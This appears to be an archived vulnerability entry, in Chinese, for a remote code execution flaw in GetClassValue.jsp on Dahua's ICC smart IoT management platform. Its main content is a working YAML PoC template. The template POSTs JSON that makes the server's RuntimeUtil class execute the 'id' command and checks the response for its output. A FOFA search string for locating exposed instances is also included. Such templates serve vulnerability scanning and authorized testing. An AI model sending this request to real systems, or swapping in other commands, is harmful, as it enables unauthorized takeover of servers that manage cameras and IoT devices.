---
title: 'dahua-icc-getclassvalue-rce: 大华 ICC 智能物联综合管理平台 GetClassValue RCE'
cve: ''
severity: 高危
type: ''
vendor: 大华
product: 大华ICC智能物联综合管理平台
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dahua-icc-getclassvalue-rce.yaml
biupoc_url: https://poc.biu.life/ti/k7ou4RM0lZIICNdQbvkRWKYOKFiUdg2EY3q-ReXv320rN-u6rE8qCOweYywrIpFwCv8CM_SW6-ikzdOYRmfmBvaAsRIyyyhIG-OX7NTgwCwxuHIVVd-zw8QUQACWaBzpzWQgtREiwU3o25KEgAfq
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/dahua/dahua-icc-getclassvalue-rce.yaml
- https://pentest-tools.com/vulnerabilities-exploits/dahua-getclassvalue-remote-code-execution_27295
- https://github.com/tongshuang2022/dahua_GetClassValue_rce
- https://s4e.io/tools/dahua-icc-rce-scanner
- https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dahua-icc-getclassvalue-rce.yaml
- https://it.idocdown.com/app/articles/blogs/detail/18175
- https://www.wlaqsys.com/archives/12114
- https://s4e.io/tools/dahua-intelligent-iot-integrated-management-platform-remote-code-execution
---

# dahua-icc-getclassvalue-rce: 大华 ICC 智能物联综合管理平台 GetClassValue RCE

> 数据来源：[BiuPoC](https://poc.biu.life/ti/k7ou4RM0lZIICNdQbvkRWKYOKFiUdg2EY3q-ReXv320rN-u6rE8qCOweYywrIpFwCv8CM_SW6-ikzdOYRmfmBvaAsRIyyyhIG-OX7NTgwCwxuHIVVd-zw8QUQACWaBzpzWQgtREiwU3o25KEgAfq) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：大华ICC智能物联综合管理平台
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

大华智能物联综合管理平台GetClassValue.jsp存在远程代码执行漏洞，攻击者可获取服务器权限fofa: app="dahua-智能物联综合管理平台"

## PoC

```yaml
id: dahua-icc-getclassvalue-rce

info:
  name: 大华 ICC 智能物联综合管理平台 GetClassValue RCE
  author: avic123
  severity: critical
  verified: true
  description: |-
    大华智能物联综合管理平台GetClassValue.jsp存在远程代码执行漏洞，攻击者可获取服务器权限
    fofa: app="dahua-智能物联综合管理平台"
  reference:
    - https://cn-sec.com/archives/3585607.html
  tags: dahua,icc,rce
  created: 2025/01/06

rules:
  r0:
    request:
      method: POST
      path: /evo-apigw/admin/API/Developer/GetClassValue.jsp
      headers:
        Content-Type: application/json
      body: |
        {
          "data": {
            "clazzName": "com.dahua.admin.util.RuntimeUtil",
            "methodName": "syncexecReturnInputStream",
            "fieldName": ["id"]
          }
        }
    expression: response.status == 200 && "((u|g)id|groups)=[0-9]{1,4}\\([a-z0-9]+\\)".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_dahua-icc-getclassvalue-rce-大华-icc-智能物联综合管理平台-getclassvalue-rce.yaml`](../../pocs/2025/2025_dahua-icc-getclassvalue-rce-大华-icc-智能物联综合管理平台-getclassvalue-rce.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/dahua/dahua-icc-getclassvalue-rce.yaml
- https://pentest-tools.com/vulnerabilities-exploits/dahua-getclassvalue-remote-code-execution_27295
- https://github.com/tongshuang2022/dahua_GetClassValue_rce
- https://s4e.io/tools/dahua-icc-rce-scanner
- https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dahua-icc-getclassvalue-rce.yaml
- https://it.idocdown.com/app/articles/blogs/detail/18175
- https://www.wlaqsys.com/archives/12114
- https://s4e.io/tools/dahua-intelligent-iot-integrated-management-platform-remote-code-execution
